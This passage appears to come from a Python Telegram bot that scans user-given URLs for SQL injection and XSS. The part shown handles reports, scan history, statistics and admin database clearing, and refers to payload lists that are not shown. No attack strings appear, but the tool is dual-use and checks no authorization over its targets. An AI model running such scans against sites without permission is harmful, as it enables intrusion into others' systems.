        report_data['vulnerabilities'].append(vuln)
        
        if result[5] == 'HIGH':
            high_count += 1
        elif result[5] == 'MEDIUM':
            medium_count += 1
        else:
            low_count += 1
    
    # Save report
    save_report(target_url, len(results), report_data, user_id)
    
    # Generate readable report
    report_text = f"""
📊 **SECURITY SCAN REPORT**
───────────────────────
**Target URL:** {target_url}
**Scan Date:** {report_data['scan_date']}
**Total Vulnerabilities:** {len(results)}

**Severity Breakdown:**
🔴 HIGH: {high_count}
🟡 MEDIUM: {medium_count}
🟢 LOW: {low_count}

**Top Vulnerabilities:**
"""
    
    for i, vuln in enumerate(report_data['vulnerabilities'][:10]):
        report_text += f"\n{i+1}. **{vuln['type']}** - {vuln['severity']}\n"
        report_text += f"   `{vuln['payload'][:50]}...`\n"
    
    if len(results) > 10:
        report_text += f"\n... and {len(results) - 10} more vulnerabilities"
    
    report_text += "\n\n⚠️ **Recommendations:**"
    if high_count > 0:
        report_text += "\n• Immediate attention required for HIGH severity issues"
    if medium_count > 0:
        report_text += "\n• Address MEDIUM severity issues promptly"
    report_text += "\n• Implement input validation and output encoding"
    report_text += "\n• Use parameterized queries for database operations"
    
    await update.message.reply_text(report_text)

async def scan_history(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "scan_history")
    
    user_id = update.effective_user.id
    is_admin = user_id == ADMIN_CHAT_ID
    
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    
    if is_admin:
        c.execute('''SELECT target_url, scan_type, COUNT(*) as count 
                     FROM scan_results 
                     GROUP BY target_url, scan_type 
                     ORDER BY MAX(timestamp) DESC LIMIT 10''')
    else:
        c.execute('''SELECT target_url, scan_type, COUNT(*) as count 
                     FROM scan_results 
                     WHERE user_id = ?
                     GROUP BY target_url, scan_type 
                     ORDER BY MAX(timestamp) DESC LIMIT 10''', (user_id,))
    
    results = c.fetchall()
    conn.close()
    
    if not results:
        await update.message.reply_text("📝 No scan history found")
        return
    
    history_text = "📊 **Scan History (Last 10):**\n\n"
    for result in results:
        history_text += f"**Target:** {result[0]}\n"
        history_text += f"**Scan Type:** {result[1]}\n"
        history_text += f"**Vulnerabilities Found:** {result[2]}\n\n"
    
    await update.message.reply_text(history_text)

async def stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "stats")
    
    user_id = update.effective_user.id
    
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    
    # Get user stats
    c.execute('''SELECT COUNT(*) FROM scan_results WHERE user_id = ?''', (user_id,))
    user_scans = c.fetchone()[0]
    
    c.execute('''SELECT COUNT(DISTINCT target_url) FROM scan_results WHERE user_id = ?''', (user_id,))
    user_targets = c.fetchone()[0]
    
    c.execute('''SELECT COUNT(*) FROM scan_results WHERE user_id = ? AND severity = "HIGH"''', (user_id,))
    user_high_vulns = c.fetchone()[0]
    
    conn.close()
    
    stats_text = f"""
📈 **Your Statistics**
────────────────
**Total Scans:** {user_scans}
**Targets Tested:** {user_targets}
**High Severity Vulns Found:** {user_high_vulns}
**SQLi Payloads Available:** {len(SQLI_PAYLOADS)}
**XSS Payloads Available:** {len(XSS_PAYLOADS)}
"""
    
    await update.message.reply_text(stats_text)

async def admin_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_CHAT_ID:
        await update.message.reply_text("❌ Hanya admin yang bisa mengakses statistik ini.")
        return
    
    await log_user_activity(update, "admin_stats")
    
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    
    # Get total stats
    c.execute('''SELECT COUNT(*) FROM scan_results''')
    total_scans = c.fetchone()[0]
    
    c.execute('''SELECT COUNT(DISTINCT user_id) FROM users''')
    total_users = c.fetchone()[0]
    
    c.execute('''SELECT COUNT(*) FROM scan_results WHERE severity = "HIGH"''')
    total_high_vulns = c.fetchone()[0]
    
    c.execute('''SELECT username, COUNT(*) as scan_count 
                 FROM scan_results sr
                 JOIN users u ON sr.user_id = u.user_id
                 GROUP BY sr.user_id 
                 ORDER BY scan_count DESC LIMIT 5''')
    top_users = c.fetchall()
    
    c.execute('''SELECT target_url, COUNT(*) as vuln_count 
                 FROM scan_results 
                 GROUP BY target_url 
                 ORDER BY vuln_count DESC LIMIT 5''')
    top_targets = c.fetchall()
    
    conn.close()
    
    stats_text = f"""
👑 **Admin Statistics**
────────────────
**Total Scans:** {total_scans}
**Total Users:** {total_users}
**High Severity Vulns:** {total_high_vulns}

**Top 5 Users:**
"""
    
    for i, (username, scan_count) in enumerate(top_users, 1):
        stats_text += f"{i}. @{username or 'N/A'}: {scan_count} scans\n"
    
    stats_text += "\n**Top 5 Targets:**\n"
    for i, (target, vuln_count) in enumerate(top_targets, 1):
        stats_text += f"{i}. {target[:30]}...: {vuln_count} vulns\n"
    
    await update.message.reply_text(stats_text)

async def clear_history(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id != ADMIN_CHAT_ID:
        await update.message.reply_text("❌ Hanya admin yang bisa menghapus history.")
        return
    
    await log_user_activity(update, "clear_history")
    
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    c.execute('''DELETE FROM scan_results''')
    c.execute('''DELETE FROM reports''')
    conn.commit()
    conn.close()
    
    await update.message.reply_text("✅ All scan history cleared")
    await notify_admin("🗑️ <b>Database Cleared</b>\nAll scan history has been cleared by admin.")

def main():
    # Initialize database
    init_db()
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("sqli", sqli_scan))
    application.add_handler(CommandHandler("xss", xss_scan))
    application.add_handler(CommandHandler("post_scan", post_scan))
    application.add_handler(CommandHandler("header_scan", header_scan))
    application.add_handler(CommandHandler("full_scan", full_scan))
    application.add_handler(CommandHandler("generate_report", generate_report))
    application.add_handler(CommandHandler("payloads", payloads_info))
    application.add_handler(CommandHandler("history", scan_history))
    application.add_handler(CommandHandler("stats", stats))
    application.add_handler(CommandHandler("admin_stats", admin_stats))
    application.add_handler(CommandHandler("clear", clear_history))
    
    print("🤖 Advanced Security Scanner Bot is running...")
    print(f"📊 Loaded {len(SQLI_PAYLOADS)} SQLi payloads")
    print(f"📊 Loaded {len(XSS_PAYLOADS)} XSS payloads")
    print(f"👑 Admin Chat ID: {ADMIN_CHAT_ID}")
    
    # Send startup notification to admin
    async def send_startup_notification():
        await notify_admin("🤖 <b>Bot Started Successfully</b>\nSecurity Scanner Bot is now online and ready!")
    
    # Run the bot
    application.run_polling()

if __name__ == '__main__':
    main()